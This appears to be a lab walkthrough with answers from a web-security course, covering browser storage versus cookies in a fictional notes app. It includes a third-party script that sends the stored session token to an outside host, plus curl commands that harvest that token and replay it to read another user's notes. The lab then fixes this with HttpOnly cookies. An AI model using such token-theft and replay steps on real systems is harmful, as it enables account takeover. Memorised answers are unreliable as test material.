# Web storage and cookies

Pier Notes keeps things in your browser that never travel to the server by themselves. That is handy for dark colours, and a gift for a thief when it is the key to your account. Compare localStorage, sessionStorage and cookies, and move the key to a better place.

[Open the lab](https://shellschool.net/tracks/foundations/#/m/15-cookies/08-web-storage) | [All write-ups](../README.md)

> Everything here is simulated and fictional. Use these skills only on systems you own or have written permission to test.

## Two drawers

### 1. Sign in as `mary`, and switch the app to dark colours. Find the entry `theme` in the DevTools, `Storage`, `Local storage`

A simple start: a setting that only you need. The server never hears that you like dark colours. The app writes it into a drawer of your browser, and reads it again when the page opens.

- The entry `theme` has the value `dark`.

### 2. One of the entries is as good as a password. What is its key?

There are three entries now. The app needs one of them to prove who you are. Ask yourself for each one: what could a stranger do with it?

- One entry is about colours, one about your role. Look at the long value.
- It begins with `tok-`.

**Answer:** `token`

### 3. Write some words into the field `New note`, but do not save them. In which of the two storages does the app keep the draft?

The app is kind: it keeps what you type, before you save it. If you reload the page, your words are still there. Look where they lie.

- Type into the field `New note`, and do not press the button.
- Look into both: `Local storage` and `Session storage`.

**Answer:** `session storage`

### 4. Close and reopen the browser, and open the app again. What has survived: the `draft` or the `theme`?

One drawer belongs to the tab, the other one to the origin. When the browser is closed, the tab is gone, and so is its drawer. This is right for a draft, and wrong for colours.

- The menu of Tidebrowser: `Close and reopen the browser`.
- Open `https://notes.harbourline.lab/`, and look into both storages again.

**Answer:** `theme`

### 5. Every script on the page can write there, and so can you. In the console, store the entry `ship` with the value `Tern`

The storage has no lock and no owner inside the page. Whatever runs on this page may read and write everything. The console runs inside the page, so you may do it, too.

- Look into `Local storage` afterwards.

## Who may do what?

### 6. Look at the request to `/api/notes`. Storage never travels by itself, so the script puts the token into a header. Which one?

A cookie would travel by itself. An entry in the storage stays where it is, until a script takes it out and puts it into a request. Find the place where this happens.

- Reload the app. `Network`, click the request `notes`, tab `Headers`.
- Look under `Request headers` for your token. It begins with `tok-`.

**Answer:** `Authorization`

### 7. Change the entry `role` to `admin`, and reload the app. A new button appears. Press it. Which status does the server answer?

The app reads your role from the storage, and shows a button to admins. You own the storage, so you can promote yourself. The interesting question is what the server thinks about it.

- In `Local storage`, click the value of `role`, and write `admin`. Reload the page.
- Press `Delete all notes of everybody`. It says: The server said no.

**Answer:** `403`

### 8. Open the same app with `http://` instead of `https://`. Its local storage is empty there

The same host, the same app, only one letter less. For the storage, this is a different house. Your token is not there, and the page asks you to sign in.

- It has no token.
- Scheme, host and port must all be the same.

## Somebody reads along

### 9. The weather window is a script from `widgets.example`. It runs inside our page, so it can read our storage. Open `https://widgets.example/seen`, and see what it has sent home

At the bottom of the page stands the weather. It comes from another company, as a script. Last week this script got a new version. Look at the page where the company collects its "statistics".

- The newest entry is at the top.
- Your whole local storage is in it, with the token.

### 10. Be the owner of the weather window: read the notes of Mary with this token, with curl

Is it really so bad? Try it from the other side. You are somewhere else, without a browser and without a password. You have only the text that the weather window has sent you.

```
T=$(curl -s https://widgets.example/seen | grep -o 'tok-[0-9a-f]*' | head -1); echo $T
curl -H "Authorization: Bearer $T" https://notes.harbourline.lab/api/notes
```

## A better place

### 11. Move the key: in `/srv/notes/settings.py`, set `TOKEN_STORE` to `"cookie"`. Restart the service `notes`, and sign in again

The app does not need to see the key. It only needs that the key travels. A cookie does this by itself, and with `HttpOnly` no script can read it.

```
sudo sed -i 's/^TOKEN_STORE.*/TOKEN_STORE = "cookie"/' /srv/notes/settings.py
sudo systemctl restart notes
```

### 12. Look at `https://widgets.example/seen` once more. The newest entry has no token any more

The weather window still runs, and still sends everything home that it can find. See what it finds now. This is the difference that one word in a cookie makes.

- It has `role` and `theme`, but no token, and `cookie` is empty.

### 13. Nobody needs a weather window that collects data. Switch it off with `WIDGET`, and let the browser forget everything at the sign-out with `CLEAR_SITE_DATA`

A thief in the house is still a thief, even if the key is in the safe. The script could press buttons in your name. So it must go. And while you are in the file, let the app clean up after itself.

```
sudo sed -i 's/^WIDGET.*/WIDGET = False/; s/^CLEAR_SITE_DATA.*/CLEAR_SITE_DATA = True/' /srv/notes/settings.py
sudo systemctl restart notes
```

### 14. Sign out of the app. The local storage of Pier Notes must be empty now

The last person has gone home, and the computer stands in the hall. What does it still know? With one header, the server asks the browser to forget the cookies and the storage of this app.

- In `Network`, the request `logout` has the header `clear-site-data`.
